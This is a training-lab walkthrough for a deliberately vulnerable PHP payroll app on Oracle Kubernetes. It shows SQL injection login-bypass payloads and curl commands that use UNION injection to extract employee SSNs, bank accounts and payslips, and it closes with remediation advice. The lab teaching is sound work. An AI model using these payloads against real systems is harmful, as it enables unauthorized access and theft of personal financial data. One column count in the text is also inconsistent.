# SQL Injection on Login — Module 2

## Objective

Bypass authentication on the HR Payroll application via **SQL injection** in the login form, then escalate to extract sensitive employee data including SSNs and bank account numbers.

## Prerequisites

- Access to the OCIGoat Module 2 HR Payroll application URL (OKE LoadBalancer external IP)
- A web browser
- `curl` (for command-line exploitation)

## Steps

### 1. Understand the Login Query

The PHP login page (`login.php`) constructs the SQL query by concatenating user input directly:

```php
$query = "SELECT * FROM users WHERE username='$username' AND password='$password'";
```

There is no parameterized query or input sanitization.

### 2. Basic Authentication Bypass

Navigate to the login page at `http://<LOADBALANCER_IP>/login.php` and enter:

- **Username:** `' OR 1=1 --`
- **Password:** `anything`

Click **Sign In**.

**What happens:** The query becomes:

```sql
SELECT * FROM users WHERE username='' OR 1=1 --' AND password='anything'
```

The `--` comments out the rest of the query. `OR 1=1` is always true, so the query returns the first user in the database. You are logged in as that user.

### 3. Targeted Admin Login

To log in specifically as the admin user:

- **Username:** `admin' --`
- **Password:** `anything`

The query becomes:

```sql
SELECT * FROM users WHERE username='admin' --' AND password='anything'
```

This returns the admin user regardless of password. You are redirected to `admin/admin-index.php`.

### 4. Verify via curl

```bash
# Authentication bypass
curl -X POST "http://<LOADBALANCER_IP>/login.php" \
  -d "username=' OR 1=1 --&password=x&submit=1" \
  -v

# The response redirects to the appropriate dashboard
```

### 5. Extract Employee SSN and Bank Account Data

Once logged in as admin or HR manager, navigate to pages that display employee data. Alternatively, use UNION-based injection to extract data directly:

**Discover the number of columns:**

```bash
# Via the login form (error-based enumeration)
# Username: ' ORDER BY 1 --
# Username: ' ORDER BY 2 --
# ...until error occurs
```

The `users` table has 5 columns (`id`, `username`, `password`, `role`, `email`, `created_at`).

**UNION-based extraction of employee SSNs:**

Log in first, then exploit any SQL injection point (e.g., in search or URL parameters). On pages that query the `employees` table:

```bash
# Extract SSN and bank account data
curl -b "PHPSESSID=<session_id>" \
  "http://<LOADBALANCER_IP>/admin/admin-index.php?sort=ASC UNION SELECT 1,2,3,ssn,bank_account,6,7,8,9,10,11,12 FROM employees --"
```

### 6. Read Payslip Data via UNION Injection

```bash
# Extract payslip data
curl -b "PHPSESSID=<session_id>" \
  "http://<LOADBALANCER_IP>/user/payslips.php?id=0 UNION SELECT 1,2,pay_period,gross_pay,tax,insurance,retirement,net_pay FROM payslips --"
```

**Expected Output:**

| Employee | SSN | Bank Account | Salary |
|---|---|---|---|
| John Smith | 123-45-6789 | US98BOFA123456789012 | $125,000 |
| Alice Johnson | 234-56-7890 | US98BOFA234567890123 | $135,000 |
| ... | ... | ... | ... |

## Expected Output

- Successful login as admin without knowing the password
- Access to the admin dashboard
- Employee SSNs, bank account numbers, and salary data extracted
- Payslip financial records accessed

## Explanation

### Why It Works

The `login.php` uses **string concatenation** to build the SQL query:

```php
$username = $_POST['username'];
$password = $_POST['password'];
$query = "SELECT * FROM users WHERE username='$username' AND password='$password'";
$result = $conn->query($query);
```

`$_POST['username']` is used directly with no `mysqli_real_escape_string()`, prepared statements, or input validation. The application also:

- Stores passwords in **plaintext** (`admin123`, `hr123456`, `password1`–`password10`)
- Stores SSNs and bank accounts in plaintext in the `employees` table
- Uses weak default credentials (`admin`/`admin123`)

### OCI Context

The application runs on OKE (Oracle Container Engine for Kubernetes) as a privileged pod. The MySQL database runs as a separate pod in the same namespace (`hr-payroll`) with no root password (`MYSQL_ROOT_PASSWORD=""`). The database dump stored in Object Storage (`hr-backups` bucket) contains the same vulnerable data and can be accessed via the PAR URL created by Terraform.

The Kubernetes ConfigMap leaks database connection details:

```hcl
data = {
  DB_HOST     = "mysql-service"
  DB_USER     = "root"
  DB_PASSWORD = ""
  DB_NAME     = "hr_payroll"
}
```

### Attack Chain

```
SQL Injection on login form
        │
        ▼
Authentication bypass (login as admin)
        │
        ▼
Access admin dashboard → view employee records
        │
        ▼
UNION injection → extract SSNs, bank accounts, payslips
        │
        ▼
Full PII and financial data compromise
```

### Remediation

1. **Use prepared statements:** Replace string concatenation with parameterized queries.
2. **Hash passwords:** Use `password_hash()` and `password_verify()` in PHP — never store plaintext.
3. **Encrypt PII:** SSNs and bank accounts should be encrypted at rest using OCI Vault.
4. **Input validation:** Whitelist expected characters for usernames.
5. **Set a database root password:** Never deploy MySQL with an empty root password.
6. **Use Kubernetes Secrets properly:** Store database credentials in OCI Vault, not ConfigMaps.
